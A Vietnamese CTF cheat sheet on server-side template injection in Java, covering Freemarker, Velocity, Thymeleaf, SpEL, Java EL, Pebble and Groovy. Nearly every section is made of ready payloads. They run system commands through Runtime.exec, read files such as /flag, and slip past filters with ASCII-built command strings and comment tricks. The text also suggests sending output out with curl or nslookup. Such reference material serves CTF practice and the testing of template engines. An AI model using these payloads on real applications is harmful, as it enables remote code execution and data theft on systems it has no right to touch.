# SSTI trong Java

Java có nhiều template engine và ngôn ngữ biểu thức (expression language). Bài CTF thường gặp **Freemarker**, **Velocity**, **Thymeleaf** và **Spring Expression Language (SpEL)**. Khác với Python hay Node.js, payload Java dài và rườm rà hơn vì phải gọi qua reflection, nhưng ý tưởng vẫn là đi tới `java.lang.Runtime` để chạy lệnh.

> **Chưa chạy thử.** Các payload trong trang được đối chiếu từ PayloadsAllTheThings và tài liệu của PortSwigger. Phiên bản engine ảnh hưởng rất nhiều tới việc payload có chạy hay không, nên hãy thử nhiều biến thể.

## Mục lục

- [Nhận diện](#nhận-diện)
- [Freemarker](#freemarker)
- [Velocity](#velocity)
- [Thymeleaf và Spring](#thymeleaf-và-spring)
- [Java EL](#java-el)
- [Pebble](#pebble)
- [Groovy](#groovy)

## Nhận diện

| Gửi | Kết quả gợi ý |
|---|---|
| `${7*7}` ra `49`, `${"a"?upper_case}` ra `A` | Freemarker (toán tử `?` là đặc trưng của Freemarker) |
| `#set($x=7*7)$x` ra `49` | Velocity |
| `[[${7*7}]]` ra `49` | Thymeleaf |
| `${T(java.lang.Integer).valueOf('1')}` ra `1` | Spring Expression Language |
| `{{'a'.toUpperCase()}}` ra `A` | Jinjava, Pebble |
| Lỗi có chữ `freemarker.core`, `org.apache.velocity`, `org.thymeleaf`, `SpelEvaluationException` | Đọc thẳng tên engine từ lỗi |

## Freemarker

```text
${"freemarker.template.utility.Execute"?new()("id")}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
[#assign ex='freemarker.template.utility.Execute'?new()]${ex('id')}
```

`?new()` tạo một đối tượng từ tên lớp. Lớp `freemarker.template.utility.Execute` có sẵn trong Freemarker, gọi nó với một chuỗi là chạy lệnh đó. Dòng thứ ba dùng cú pháp ngoặc vuông, hữu ích khi `<` bị lọc.

**Khi `?new()` bị chặn** (Freemarker cấu hình `TemplateClassResolver` an toàn), bạn đi qua một đối tượng mà ứng dụng truyền vào template, ví dụ `article`:

```text
<#assign classloader=article.class.protectionDomain.classLoader>
<#assign owc=classloader.loadClass("freemarker.template.ObjectWrapper")>
<#assign dwf=owc.getField("DEFAULT_WRAPPER").get(null)>
<#assign ec=classloader.loadClass("freemarker.template.utility.Execute")>
${dwf.newInstance(ec,null)("id")}
```

**Đọc tệp** qua một đối tượng có sẵn (thay `product` bằng biến thật của bài):

```text
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/flag').toURL().openStream().readAllBytes()?join(" ")}
```

Kết quả là dãy số byte, đổi lại thành chữ bằng CyberChef ("From Decimal").

## Velocity

```text
#set($e="")
#set($str=$e.getClass().forName("java.lang.String"))
#set($chr=$e.getClass().forName("java.lang.Character"))
#set($rt=$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null))
#set($p=$rt.exec("id"))
$p.waitFor()
#set($out=$p.getInputStream())
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end
```

Ý tưởng: từ một chuỗi rỗng lấy ra các lớp `String`, `Character`, `Runtime` bằng reflection, chạy lệnh, rồi đọc từng byte kết quả và đổi thành ký tự. Dòng `$p.waitFor()` in ra mã thoát (thường là `0`) và chờ lệnh chạy xong trước khi đọc kết quả.

## Thymeleaf và Spring

**Biểu thức trong template:**

```text
[[${7*7}]]
[[${T(java.lang.Runtime).getRuntime().exec('id')}]]
```

**Tiêm vào tên view.** Đây là lỗi kinh điển của ứng dụng Spring dùng Thymeleaf: controller trả về tên view ghép từ dữ liệu người dùng, ví dụ `return "user/" + lang;`. Thymeleaf hiểu `__${...}__` là biểu thức cần tính **trước** khi tìm view:

```text
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).next()}__::.x
```

Dòng thứ hai đưa kết quả lệnh vào tên view, nên nó hiện ra trong thông báo lỗi "không tìm thấy template". Các bản Thymeleaf mới chặn bớt cách gọi `T(...)` trong một số ngữ cảnh, nên đây chủ yếu là payload cho bản cũ.

**Spring Expression Language (SpEL)**, gặp ở các tham số được đưa vào `@Value`, Spring Cloud, hay code tự gọi `SpelExpressionParser`:

```text
${T(java.lang.System).getenv()}
${T(java.lang.Runtime).getRuntime().exec('id')}
#{T(java.lang.Runtime).getRuntime().exec('id')}
```

`T(tên.lớp)` là cú pháp của SpEL để lấy một lớp Java. `exec()` trả về đối tượng tiến trình chứ không phải kết quả, nên hãy dùng lệnh gửi dữ liệu ra ngoài (`curl`, `nslookup`) hoặc ghi ra tệp.

## Java EL

Java Expression Language (JSP, JSF, Jakarta EE):

```text
${7*7}
${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}
${''.getClass().forName('java.lang.String').getConstructor(''.getClass().forName('[B')).newInstance(''.getClass().forName('java.lang.Runtime').getRuntime().exec('id').inputStream.readAllBytes())}
```

Dòng cuối đọc toàn bộ kết quả lệnh thành mảng byte, rồi tạo một chuỗi từ mảng đó để in ra trang.

## Pebble

```text
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}
{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(([bytes]).toArray()) }}
```

Bản Pebble cũ (trước 3.0.9) đơn giản hơn: `{{ variable.getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}`. Chỉ số `methods[6]` có thể khác nhau giữa các bản Java, nếu lỗi hãy thử các số lân cận.

## Groovy

```text
${"id".execute().text}
${new File('/flag').text}
${x=new/**/String();for(i/**/in[105,100]){x+=((char)i).toString()};x.execute().text}
```

Dòng cuối tạo chữ `id` từ mã ASCII (105, 100) để né bộ lọc từ khoá, và dùng `/**/` thay dấu cách.
